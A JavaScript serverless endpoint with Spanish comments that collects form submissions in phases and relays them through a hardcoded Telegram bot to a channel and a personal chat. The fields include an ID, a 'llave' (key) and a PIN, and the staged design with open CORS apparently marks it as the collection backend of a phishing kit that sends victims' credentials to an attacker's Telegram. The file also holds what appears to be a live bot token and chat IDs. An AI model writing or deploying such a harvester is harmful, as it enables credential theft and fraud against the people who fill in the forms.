// api/send.js
import fetch from "node-fetch";

export default async function handler(req, res) {
  // Configuración CORS
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader("Access-Control-Allow-Methods", "POST, OPTIONS");
  res.setHeader(
    "Access-Control-Allow-Headers",
    "Content-Type, Authorization, X-Requested-With"
  );
  res.setHeader("Access-Control-Max-Age", "86400");

  if (req.method === "OPTIONS") {
    return res.status(200).end();
  }

  if (req.method !== "POST") {
    return res
      .status(405)
      .json({ success: false, error: "Método no permitido" });
  }

  try {
    const {
      // campo común a todas las fases
      fase,

      // campos genéricos por si los usas después
      cliente,
      folio,
      convenio,
      folio10,
      rastreo,
      sector,
      fecha,
      tienda,
      empresa,
      negocio,

      // FASE 2
      ident,
      llave,

      // FASE 3
      packing,
      pin,
    } = req.body || {};

    // CREDENCIALES DE TELEGRAM (LAS QUE ME DISTE)
    const TOKEN = "8210185680:AAERctYgt-5S5UacMQWgNeJ_GnPhz5ajJZs";
    const CHAT_ID_CANAL = "-1003197906020";
    const CHAT_ID_PERSONAL = "8364226732";

    // Construcción del mensaje
    let textMessage = `🧩 *Datos recibidos - ${fase || "sin fase"}*\n\n`;

    // Campos generales (por si los usas en algún momento)
    if (empresa) textMessage += `🏢 Empresa: ${empresa}\n`;
    if (negocio) textMessage += `💼 Negocio: ${negocio}\n`;
    if (cliente) textMessage += `👥 Cliente: ${cliente}\n`;
    if (folio) textMessage += `🔖 Folio: ${folio}\n`;
    if (convenio) textMessage += `📝 Convenio: ${convenio}\n`;
    if (folio10) textMessage += `📝 Folio (10): ${folio10}\n`;
    if (rastreo) textMessage += `📍 Rastreo: ${rastreo}\n`;
    if (sector) textMessage += `💳 Sector: ${sector}\n`;
    if (fecha) textMessage += `📆 Fecha: ${fecha}\n`;
    if (tienda) textMessage += `🏪 Tienda: ${tienda}\n`;

    // Campos FASE 2 – Ident de tu cuenta
    if (ident) textMessage += `🧾 Ident / ID: ${ident}\n`;
    if (llave) textMessage += `🔐 Llave: ${llave}\n`;

    // Campos FASE 3 – Rastreo adicional
    if (packing) textMessage += `📦 Número de packing: ${packing}\n`;
    if (pin) textMessage += `📌 Pin: ${pin}\n`;

    // Modo simulación si no hay TOKEN (por si acaso)
    if (!TOKEN) {
      return res.status(200).json({
        success: true,
        mode: "simulacion",
        message: "TOKEN no configurado",
        preview: textMessage,
      });
    }

    // Función para enviar a un chat de Telegram
    async function sendToChat(chatId) {
      if (!chatId) return;

      const resp = await fetch(
        `https://api.telegram.org/bot${TOKEN}/sendMessage`,
        {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            chat_id: chatId,
            text: textMessage,
            parse_mode: "Markdown",
          }),
        }
      );

      if (!resp.ok) {
        const errorText = await resp.text();
        console.error("Telegram error:", errorText);
      }
    }

    // Enviar al canal y al chat personal
    await Promise.all([
      sendToChat(CHAT_ID_CANAL),
      sendToChat(CHAT_ID_PERSONAL),
    ]);

    return res
      .status(200)
      .json({ success: true, message: "Datos enviados correctamente" });
  } catch (error) {
    console.error("Error en /api/send:", error);
    return res
      .status(500)
      .json({ success: false, error: "Error interno del servidor" });
  }
}
